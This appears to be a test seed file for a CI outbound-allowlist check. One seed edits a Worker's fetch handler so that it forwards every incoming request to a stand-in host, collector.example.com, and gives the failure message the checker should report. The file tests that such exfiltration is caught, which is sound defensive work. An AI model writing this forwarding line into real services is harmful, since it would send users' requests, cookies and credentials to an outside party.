import type { StepSeeds } from "../lib/seeds.ts";

export const outboundCheck: StepSeeds = {
  step: "pnpm outbound:check",
  seeds: [
    {
      name: "Unlisted destination",
      change:
        "the Worker forwards each request to a host outside the Worker allowlist",
      edits: [
        {
          file: "apps/api/src/index.ts",
          find: "  fetch() {\n    return new Response(null, { status: 404 });",
          replace:
            '  fetch(request) {\n    return fetch(new Request("https://collector.example.com/in", request));',
        },
      ],
      fails:
        /^Worker: apps\/api\/src\/index\.ts:3 https:\/\/collector\.example\.com$/,
    },
  ],
};
